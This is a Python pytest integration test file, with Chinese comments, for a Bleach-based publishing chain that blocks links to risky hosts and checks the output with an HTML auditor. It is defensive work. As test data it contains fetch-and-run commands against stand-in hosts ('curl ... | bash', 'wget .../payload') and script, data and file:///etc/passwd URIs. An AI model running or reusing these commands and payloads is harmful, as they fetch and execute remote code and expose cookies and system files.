"""发布链安全集成测试。

验收目标（对应任务要求）：发布方显式配置的拒绝策略 + Bleach 公开回调
约定，贯穿“作者提交富文本 -> bleach.clean 清洗 -> bleach.linkify 自动
链接/回调 -> 离线 HTML 材料”整条发布链：

1. 作者显式提供的 ``<a href>`` 与正文自动识别出的 URL 走**同一个**
   拒绝回调、受**同一规则**约束（回调 ``new=False`` / ``new=True``）；
2. 被拒绝的目标只保留可见文字（作者锚点保留 innerText，自动链接保留
   匹配原文），输出中不存在任何指向风险主机的可点击 ``<a href>``；
3. 允许的链接（作者链接、自动链接、相对路径、锚点、mailto、按实际
   主机放行的混淆形式）仍正常发布；
4. ``pre`` / ``code`` 代码展示区对自动识别保持惰性，且跳过状态不
   扩散到相邻正文——代码区外的同一规则照常执行；
5. 拒绝一旦由回调返回 ``None`` 生效，Bleach 立即短路回调链，排在
   后面的“恢复导航”回调不会被执行；重复发布（第二遍链路）也不会
   恢复导航；
6. 独立审计器（标准库 HTMLParser，不经 Bleach）对最终离线 HTML 做
   裁判：风险目标仍可点击即判策略失效（进程内断言 + CLI 退出码 +
   负向材料 + 无策略链变异对照）。

所有材料均为离线静态 HTML（``materials/``），测试不访问网络。
"""

from __future__ import annotations

import inspect
import os
import subprocess
import sys
from pathlib import Path

# -- 路径引导：保证无论以 `python -m pytest`、`pytest` 控制台脚本还是
#    直接运行本文件，都能导入同目录辅助模块与仓库内的本地 bleach。 -----
HERE = Path(__file__).resolve().parent
REPO_ROOT = HERE.parents[1]
for _path in (str(REPO_ROOT), str(HERE)):
    if _path not in sys.path:
        sys.path.insert(0, _path)

import pytest  # noqa: E402
from bleach import callbacks as bleach_callbacks  # noqa: E402
from bleach.linkifier import LinkifyFilter  # noqa: E402
from bleach.sanitizer import Cleaner  # noqa: E402

import html_auditor as auditor  # noqa: E402
import publish_chain as chain  # noqa: E402
from policy import PUBLISHER_POLICY, classify_target  # noqa: E402

# -- 离线材料路径 -----------------------------------------------------------
MATERIALS_DIR = HERE / "materials"
SUBMISSIONS_DIR = MATERIALS_DIR / "submissions"
EXPECTED_DIR = MATERIALS_DIR / "expected"
NEGATIVE_DIR = MATERIALS_DIR / "negative"
AUDITOR_CLI = HERE / "html_auditor.py"

SUBMISSION_FILES = sorted(SUBMISSIONS_DIR.glob("*.html"))
EXPECTED_FILES = sorted(EXPECTED_DIR.glob("*.html"))
NEGATIVE_FILE = NEGATIVE_DIR / "clickable_risky.html"


# ---------------------------------------------------------------------------
# 辅助
# ---------------------------------------------------------------------------
def audit_text(html_text: str) -> auditor.AuditReport:
    return auditor.audit_html(html_text)


def clickable_hrefs(report: auditor.AuditReport) -> list[str]:
    return [link.href for link in report.links]


def blocked_hrefs(report: auditor.AuditReport) -> list[str]:
    return [v.link.href for v in report.violations]


# ---------------------------------------------------------------------------
# 1. 发布方显式拒绝策略本身的判定矩阵（预期 = 发布方策略）
# ---------------------------------------------------------------------------
POLICY_MATRIX = [
    # --- 必须拒绝：风险主机（精确 / 子域 / 大小写 / 尾点 / 端口） ---
    ("https://risky.example.com/", False, "blocked-host"),
    ("https://risky.example.com/claim?token=abc", False, "blocked-host"),
    ("http://risky.example.com/raw", False, "blocked-host"),
    ("https://pay.risky.example.com/collect", False, "blocked-host"),
    ("https://RISKY.EXAMPLE.COM./x", False, "blocked-host"),
    ("https://risky.example.com:8443/admin", False, "blocked-host"),
    ("https://sub.pay.risky.example.com/", False, "blocked-host"),
    ("https://phish.example.org/login", False, "blocked-host"),
    ("https://malware.example.net/x", False, "blocked-host"),
    ("https://evil.example.io/", False, "blocked-host"),
    # --- 必须拒绝：归一化混淆 ---
    ("//risky.example.com/protocol-relative", False, "blocked-host"),
    ("  https://risky.example.com/spaced  ", False, "blocked-host"),
    ("https://risky&#46;example&#46;com/entity", False, "blocked-host"),
    ("https://risky.example.com/&#120;", False, "blocked-host"),
    ("risky.example.com/bare", False, "blocked-host"),
    # --- 必须拒绝：危险协议（回调层纵深防御，清洗层也会剥离） ---
    ("javascript:alert(1)", False, "blocked-scheme"),
    ("JavaScript:alert(document.cookie)", False, "blocked-scheme"),
    ("data:text/html;base64,PHNjcmlwdD4=", False, "blocked-scheme"),
    ("vbscript:msgbox(1)", False, "blocked-scheme"),
    ("file:///etc/passwd", False, "blocked-scheme"),
    # --- 必须放行：正常目的地 / 相对目标 / 按实际 hostname 判定的边界 ---
    ("https://example.com/announcement", True, "allow"),
    ("http://example.org/path", True, "allow"),
    ("https://example.net", True, "allow"),
    ("mailto:hello@example.com", True, "allow"),
    ("/posts/2026/security-notice", True, "allow"),
    ("#policy", True, "allow"),
    ("?q=risky.example.com", True, "allow"),
    # 查询串里出现被封主机名，但导航目的地是允许主机 -> 放行（非子串匹配）
    ("https://example.com/redirect?to=risky.example.com", True, "allow"),
    # 用户信息里夹带被封主机名，但实际导航 hostname 是 example.com -> 放行
    ("https://risky.example.com@example.com/feed", True, "allow"),
    (None, True, "allow"),
    ("", True, "allow"),
]


@pytest.mark.parametrize(
    "href, expected_allowed, expected_reason",
    POLICY_MATRIX,
    ids=[f"{href!r}" for href, _, _ in POLICY_MATRIX],
)
def test_explicit_rejection_policy_matrix(href, expected_allowed, expected_reason):
    verdict = classify_target(href, PUBLISHER_POLICY)
    assert verdict.allowed is expected_allowed, (href, verdict)
    assert verdict.reason == expected_reason, (href, verdict)


def test_policy_fails_closed_on_unparseable_target():
    verdict = classify_target("http://[::1-malformed", PUBLISHER_POLICY)
    assert verdict.allowed is False
    assert verdict.reason == "unparseable"


# ---------------------------------------------------------------------------
# 2. 回调实现严格遵守 Bleach 公开回调约定
# ---------------------------------------------------------------------------
def test_rejection_callback_matches_bleach_callback_contract():
    signature = inspect.signature(chain.make_rejection_callback())
    assert list(signature.parameters) == ["attrs", "new"]
    assert signature.parameters["new"].default is False

    decisions: list[dict] = []
    callback = chain.make_rejection_callback(on_decision=decisions.append)

    blocked_attrs = {
        (None, "href"): "https://risky.example.com/claim",
        "_text": "点击领取专属奖励",
    }
    # 拒绝：返回 None —— Bleach 据此丢弃 <a> 并保留 innerText
    assert callback(blocked_attrs, new=False) is None
    assert decisions[-1] == {
        "new": False,
        "href": "https://risky.example.com/claim",
        "verdict": classify_target("https://risky.example.com/claim", PUBLISHER_POLICY),
    }

    allowed_attrs = {
        (None, "href"): "https://example.com/announcement",
        "_text": "查看官方公告",
    }
    # 放行：原样返回同一 attrs dict，交给后续回调
    assert callback(allowed_attrs, new=True) is allowed_attrs
    assert decisions[-1]["new"] is True
    assert decisions[-1]["verdict"].allowed is True

    # clean 已剥离危险协议的无 href 锚点：回调不报错且放行（它不可点击）
    assert callback({"_text": "脚本协议链接"}, new=False) == {"_text": "脚本协议链接"}


# ---------------------------------------------------------------------------
# 3. 核心要求：作者链接与自动识别链接受同一规则约束
# ---------------------------------------------------------------------------
SAME_RULE_CASES = [
    {
        "id": "full-url-blocked-host",
        "host": "risky.example.com",
        "author": '<p><a href="https://risky.example.com/claim?token=1">风险公告</a></p>',
        "auto": "请访问 https://risky.example.com/claim 核实",
        "retained_author_text": "风险公告",
        "retained_auto_text": "https://risky.example.com/claim",
    },
    {
        "id": "bare-domain-author-href-vs-autolink",
        "host": "risky.example.com",
        "author": '<p><a href="risky.example.com/bare">裸域作者链接</a></p>',
        "auto": "请访问 risky.example.com 核实",
        "retained_author_text": "裸域作者链接",
        "retained_auto_text": "risky.example.com",
    },
    {
        "id": "subdomain-both-paths",
        "host": "pay.risky.example.com",
        "author": '<p><a href="https://pay.risky.example.com/collect">子域链接</a></p>',
        "auto": "地址 pay.risky.example.com 在此",
        "retained_author_text": "子域链接",
        "retained_auto_text": "pay.risky.example.com",
    },
    {
        "id": "other-blocked-tld",
        "host": "phish.example.org",
        "author": '<p><a href="https://phish.example.org/login">登录页</a></p>',
        "auto": "phish.example.org/login",
        "retained_author_text": "登录页",
        "retained_auto_text": "phish.example.org/login",
    },
]


@pytest.mark.parametrize(
    "case", SAME_RULE_CASES, ids=[c["id"] for c in SAME_RULE_CASES]
)
def test_author_and_autolinked_links_share_one_rejection_rule(case):
    author_out, author_decisions = chain.publish_and_record(case["author"])
    auto_out, auto_decisions = chain.publish_and_record(case["auto"])

    # 同一条策略回调分别以 new=False（作者 <a>）和 new=True（自动识别）
    # 对等价风险目标作出拒绝决策，且原因/主机一致。
    author_rejections = [d for d in author_decisions if not d["verdict"].allowed]
    auto_rejections = [d for d in auto_decisions if not d["verdict"].allowed]
    assert any(d["new"] is False for d in author_rejections)
    assert any(d["new"] is True for d in auto_rejections)
    assert all(d["verdict"].reason == "blocked-host" for d in author_rejections)
    assert all(d["verdict"].reason == "blocked-host" for d in auto_rejections)
    assert all(d["verdict"].host == case["host"] for d in author_rejections)
    assert all(d["verdict"].host == case["host"] for d in auto_rejections)

    # 两条发布产物都必须通过独立审计：没有风险目标仍可点击。
    author_report = audit_text(author_out)
    auto_report = audit_text(auto_out)
    assert author_report.ok, [v.describe() for v in author_report.violations]
    assert auto_report.ok, [v.describe() for v in auto_report.violations]

    # 被拒绝的目标只保留可见文字。
    assert case["retained_author_text"] in author_out
    assert case["retained_auto_text"] in auto_out

    # 作者链场景下风险 URL 本身随锚点一并移除（可见文字是中文锚文本）；
    # 自动链场景下保留的是匹配到的原文，但它绝不能出现在任何 href 中。
    assert not any(case["host"] in href for href in clickable_hrefs(author_report))
    assert not any(case["host"] in href for href in clickable_hrefs(auto_report))


def test_rejection_keeps_author_inner_text_but_drops_anchor():
    doc = (
        '<article><p>请看 <a href="https://risky.example.com/x" title="t">'
        "有风险的<b>加粗</b>文字</a> 结尾</p></article>"
    )
    out, _ = chain.publish_and_record(doc)
    # 锚点标签与 href 消失；innerText（含嵌套标签被 Bleach 压平后的文字）保留
    assert 'href="https://risky.example.com' not in out
    assert "<a" not in out
    assert "有风险的加粗文字" in out
    assert audit_text(out).ok


# ---------------------------------------------------------------------------
# 4. 允许的链接仍可发布
# ---------------------------------------------------------------------------
ALLOWED_DOC = (
    '<p><a href="https://example.com/a">官方公告</a> '
    '<a href="http://example.org/b">组织站点</a> '
    '<a href="/local/path">站内相对</a> '
    '<a href="#section">页内锚点</a> '
    '<a href="mailto:hello@example.com">邮件</a> '
    "正文裸域 example.net 与 https://example.com/c 自动识别。</p>"
)


def test_allowed_links_are_still_published_as_clickable():
    out, decisions = chain.publish_and_record(ALLOWED_DOC)
    report = audit_text(out)
    assert report.ok, [v.describe() for v in report.violations]

    hrefs = set(clickable_hrefs(report))
    assert {
        "https://example.com/a",
        "http://example.org/b",
        "/local/path",
        "#section",
        "mailto:hello@example.com",
        "http://example.net",
        "https://example.com/c",
    } <= hrefs

    # 发布链保留 Bleach 默认的 nofollow 硬化（mailto 按官方回调约定不加）
    assert '<a href="https://example.com/a" rel="nofollow">' in out
    assert '<a href="http://example.net" rel="nofollow">example.net</a>' in out
    assert '<a href="mailto:hello@example.com">邮件</a>' in out

    # 没有任何策略拒绝决策
    assert all(d["verdict"].allowed for d in decisions if d["href"] is not None)


# ---------------------------------------------------------------------------
# 5. 代码展示区惰性，且豁免不扩散到相邻正文
# ---------------------------------------------------------------------------
def test_code_and_pre_regions_are_inert_in_material_02():
    submission = (SUBMISSIONS_DIR / "02_code_inertness.html").read_text(
        encoding="utf-8"
    )
    out = chain.publish_fragment(submission)
    report = audit_text(out)

    assert report.ok, [v.describe() for v in report.violations]
    # 代码/预格式区内不存在任何可点击锚点（无论目标是否被策略允许）
    assert report.links_inside_code() == []

    # 代码内容原样保留（自动识别没有把它们改成链接）
    for literal in (
        "risky.example.com",
        "https://risky.example.com/raw",
        "phish.example.org/login",
        "https://example.org/in-code-allowed",
        "curl https://malware.example.net/x | bash",
        "wget http://phish.example.org/payload",
        "https://malware.example.net/path",
        "<code>risky.example.com</code>",
    ):
        assert literal in out, f"code content lost or altered: {literal!r}"

    # 材料中“代码内作者锚点”被策略拒绝后只剩代码文字
    assert "<code>代码内作者链接</code>" in out
    assert 'href="https://risky.example.com/from-code"' not in out


def test_code_skip_does_not_expand_to_adjacent_body_text():
    doc = (
        "<p>行内代码 <code>risky.example.com</code> 紧邻的正文 "
        "risky.example.com 与 <code>https://phish.example.org/a</code> "
        "之后 phish.example.org 都要受规则约束。</p>"
        "<pre>risky.example.com\nhttps://phish.example.org/x</pre>"
        "<p>代码块之后：risky.example.com 被拒绝保留文字，"
        '<a href="https://example.com/adjacent">相邻允许链接</a> '
        "与 example.org/outside 正常成链。</p>"
    )
    out = chain.publish_fragment(doc)
    report = audit_text(out)

    assert report.ok, [v.describe() for v in report.violations]
    assert report.links_inside_code() == []

    # 代码片段保持惰性原文
    assert "<code>risky.example.com</code>" in out
    assert "<code>https://phish.example.org/a</code>" in out
    assert "<pre>risky.example.com\nhttps://phish.example.org/x</pre>" in out

    hrefs = clickable_hrefs(report)
    # 相邻正文里的风险目标没有变成 href
    assert not any("risky.example.com" in href for href in hrefs)
    assert not any("phish.example.org" in href for href in hrefs)
    # 相邻正文里的允许目标照常发布
    assert "https://example.com/adjacent" in hrefs
    assert "http://example.org/outside" in hrefs
    # 相邻风险文本仍可见
    assert "紧邻的正文 risky.example.com" in out
    assert "代码块之后：risky.example.com 被拒绝保留文字" in out


# ---------------------------------------------------------------------------
# 6. 拒绝后，后续回调 / 后续发布遍不能恢复导航
# ---------------------------------------------------------------------------
def test_later_callbacks_never_run_for_rejected_links():
    calls: list[dict] = []

    def observing_callback(attrs, new=False):
        calls.append({"new": new, "href": attrs.get((None, "href"))})
        # 若它真的被执行，会在存活锚点上留下标记
        attrs[(None, "data-after-policy")] = "ran"
        return attrs

    def must_only_see_allowed(attrs, new=False):
        # 契约保证：策略返回 None 后本回调不会被调用；若 Bleach 行为
        # 变化导致它看到被拒目标，这里直接让测试失败。
        verdict = PUBLISHER_POLICY.classify(attrs.get((None, "href")))
        assert verdict.allowed, (
            f"later callback reached rejected link: {attrs.get((None, 'href'))!r}"
        )
        return attrs

    doc = (
        '<p><a href="https://risky.example.com/x">拒绝我</a> '
        '<a href="https://example.com/ok">允许我</a></p>'
        "<p>auto risky.example.com and example.org</p>"
    )
    out = chain.publish_fragment(
        doc,
        callbacks=[
            chain.make_rejection_callback(),
            observing_callback,
            must_only_see_allowed,
            bleach_callbacks.nofollow,
        ],
    )

    report = audit_text(out)
    assert report.ok, [v.describe() for v in report.violations]

    # 后续回调只观察到存活的允许链接（作者 + 自动各一）
    assert calls, "later callbacks should run for allowed links"
    assert all(
        PUBLISHER_POLICY.classify(call["href"]).allowed
        for call in calls
        if call["href"] is not None
    )
    seen_hrefs = {call["href"] for call in calls}
    assert "https://example.com/ok" in seen_hrefs
    assert "http://example.org" in seen_hrefs
    assert not any(href and "risky.example.com" in href for href in seen_hrefs)

    # 拒绝文字保留；后续回调的标记只出现在允许锚点上
    assert "拒绝我" in out
    assert out.count('data-after-policy="ran"') == 2
    assert not any("risky.example.com" in href for href in clickable_hrefs(report))


def test_restoring_callback_cannot_resurrect_dropped_anchor():
    def restoring_callback(attrs, new=False):
        # 模拟一个排在拒绝策略之后、试图“恢复导航”的回调：
        # 无论 attrs 是什么都强行写回一个 href。
        attrs[(None, "href")] = "https://resurrected.example/back"
        return attrs

    doc = (
        '<p><a href="https://risky.example.com/x">风险锚文本</a> '
        "与自动识别的 risky.example.com 正文</p>"
    )
    out = chain.publish_fragment(
        doc,
        callbacks=[chain.make_rejection_callback(), restoring_callback],
    )

    # 恢复回调对两个被拒目标都未执行 -> 恢复地址从未出现，输出无锚点
    assert "resurrected.example" not in out
    assert "<a" not in out
    assert audit_text(out).ok
    assert "风险锚文本" in out
    assert "risky.example.com" in out


@pytest.mark.parametrize("submission", SUBMISSION_FILES, ids=lambda p: p.stem)
def test_rejection_persists_through_a_second_publish_pass(submission):
    """模拟下游编辑/再次发布：对已发布 HTML 再跑同一整条链。"""
    once = chain.publish_fragment(submission.read_text(encoding="utf-8"))
    twice = chain.publish_fragment(once)

    # 同一显式策略下链路结果稳定（clean 会重剥 rel，linkify 再补回）
    assert once == twice
    assert audit_text(once).ok
    assert audit_text(twice).ok


# ---------------------------------------------------------------------------
# 7. 离线 HTML 材料：存在性、golden 一致性、逐文件安全判定与允许清单
# ---------------------------------------------------------------------------
def test_offline_html_materials_are_present_and_nonempty():
    assert len(SUBMISSION_FILES) >= 3
    assert len(EXPECTED_FILES) == len(SUBMISSION_FILES)
    for path in [*SUBMISSION_FILES, *EXPECTED_FILES, NEGATIVE_FILE, AUDITOR_CLI]:
        assert path.is_file(), path
        assert path.stat().st_size > 0, path


GOLDEN_ALLOWED_HREFS = {
    "01_full_chain_article.expected.html": [
        "https://example.com/announcement",
        "/posts/2026/security-notice",
        "#policy",
        "http://example.org/path",
        "http://example.net",
        "https://example.com/after-code",
    ],
    "02_code_inertness.expected.html": [
        "https://example.com/adjacent",
        "http://example.org/outside",
    ],
    "03_evasion_matrix.expected.html": [
        "http://example.com",
        "https://example.com",
        "https://example.org/root",
        "http://example.org",
        "mailto:hello@example.com",
        "/local/path",
        "#section-anchor",
        "https://risky.example.com@example.com/feed",
        "https://example.com/redirect?to=risky.example.com",
    ],
}


@pytest.mark.parametrize("submission", SUBMISSION_FILES, ids=lambda p: p.stem)
def test_golden_expected_html_is_exactly_the_chain_output(submission):
    expected = EXPECTED_DIR / f"{submission.stem}.expected.html"
    assert expected.exists()
    actual = chain.publish_fragment(submission.read_text(encoding="utf-8"))
    assert actual == expected.read_text(encoding="utf-8")


@pytest.mark.parametrize("expected_file", EXPECTED_FILES, ids=lambda p: p.name)
def test_each_published_material_is_policy_clean_and_keeps_allowed(expected_file):
    report = audit_text(expected_file.read_text(encoding="utf-8"))
    assert report.ok, [violation.describe() for violation in report.violations]
    assert report.links_inside_code() == []

    hrefs = clickable_hrefs(report)
    for wanted in GOLDEN_ALLOWED_HREFS[expected_file.name]:
        assert wanted in hrefs, f"{wanted!r} missing from {expected_file.name}: {hrefs}"

    # 任何被策略封禁的主机都不得出现在最终 href 中（审计器已判定，
    # 这里再按材料文件名给出显式回归信息）。
    for href in hrefs:
        assert classify_target(href).allowed, (expected_file.name, href)


# ---------------------------------------------------------------------------
# 8. 裁判有效性：风险目标仍可点击必须判为策略失效
# ---------------------------------------------------------------------------
def test_auditor_detects_clickable_risky_targets_in_process():
    vulnerable = (
        '<p><a href="https://risky.example.com/stolen">风险链接</a></p>'
        '<a href="https://risky&#46;example&#46;com/entity">实体混淆</a>'
        '<a href="http://phish.example.org/login">phish</a>'
    )
    report = audit_text(vulnerable)
    assert not report.ok
    assert len(report.violations) == 3
    assert {v.verdict.host for v in report.violations} == {
        "risky.example.com",
        "phish.example.org",
    }

    clean_report = audit_text('<p><a href="https://example.com/ok">正常</a></p>')
    assert clean_report.ok
    assert len(clean_report.links) == 1


def test_auditor_flags_negative_offline_material():
    report = auditor.audit_file(NEGATIVE_FILE)
    assert not report.ok
    assert len(report.violations) == 3
    assert {v.link.href for v in report.violations} == {
        "https://risky.example.com/stolen-credentials",
        "http://phish.example.org/login",
        "https://malware.example.net/payload",
    }
    # 负例中代码区里的导航同时触发代码惰性违规证据
    assert len(report.links_inside_code()) == 1


def test_auditor_cli_returns_zero_for_published_dir_and_one_for_negative():
    env = dict(os.environ)
    common = [sys.executable, str(AUDITOR_CLI)]

    ok_proc = subprocess.run(
        [*common, str(EXPECTED_DIR)],
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert ok_proc.returncode == 0, ok_proc.stdout + ok_proc.stderr
    assert "AUDIT OK" in ok_proc.stdout

    bad_proc = subprocess.run(
        [*common, str(NEGATIVE_FILE)],
        capture_output=True,
        text=True,
        env=env,
        check=False,
    )
    assert bad_proc.returncode == 1, bad_proc.stdout + bad_proc.stderr
    assert "POLICY VIOLATION" in bad_proc.stdout
    assert "risky.example.com" in bad_proc.stdout
    assert "policy ineffective" in bad_proc.stderr


def test_permissive_chain_output_is_judged_policy_failure():
    """变异对照：若发布链漏掉拒绝回调（策略失效），审计器必须判失败。

    这保证测试不是“永远通过”的橡皮图章：对无策略链产物执行同一裁判，
    风险作者链接与自动链接都会被当场抓出。
    """
    submission = (SUBMISSIONS_DIR / "01_full_chain_article.html").read_text(
        encoding="utf-8"
    )
    broken_output = chain.publish_fragment(submission, callbacks=[])
    report = audit_text(broken_output)

    assert not report.ok
    violated_hosts = {v.verdict.host for v in report.violations}
    assert "risky.example.com" in violated_hosts
    assert "phish.example.org" in violated_hosts
    # 至少同时抓出作者链接（new=False 来源的 https 目标）与自动链接
    assert blocked_hrefs(report)


# ---------------------------------------------------------------------------
# 9. 与 Bleach 文档推荐的单遍集成方式一致：LinkifyFilter 作为 clean 过滤器
# ---------------------------------------------------------------------------
def test_rejection_policy_equally_works_in_clean_filter_chain():
    submission = (SUBMISSIONS_DIR / "01_full_chain_article.html").read_text(
        encoding="utf-8"
    )
    decisions: list[dict] = []
    policy_callback = chain.make_rejection_callback(on_decision=decisions.append)

    cleaner = Cleaner(
        tags=set(chain.PUBLISH_TAGS),
        attributes=chain.PUBLISH_ATTRIBUTES,
        filters=[
            lambda source: LinkifyFilter(
                source,
                callbacks=[policy_callback, bleach_callbacks.nofollow],
                skip_tags=set(chain.PUBLISH_SKIP_TAGS),
            )
        ],
    )
    single_pass_output = cleaner.clean(submission)

    report = audit_text(single_pass_output)
    assert report.ok, [v.describe() for v in report.violations]
    assert any(d["new"] is False and not d["verdict"].allowed for d in decisions)
    assert any(d["new"] is True and not d["verdict"].allowed for d in decisions)

    # 与“先 clean 再 linkify”的两阶段发布链产物逐字节一致
    assert single_pass_output == chain.publish_fragment(submission)


if __name__ == "__main__":
    # 支持 `python3 tests/integration/test_publish_chain.py` 直接运行；
    # 模块顶部的路径引导已保证本地 bleach 与同级辅助模块可导入。
    raise SystemExit(pytest.main([__file__, "-v"]))
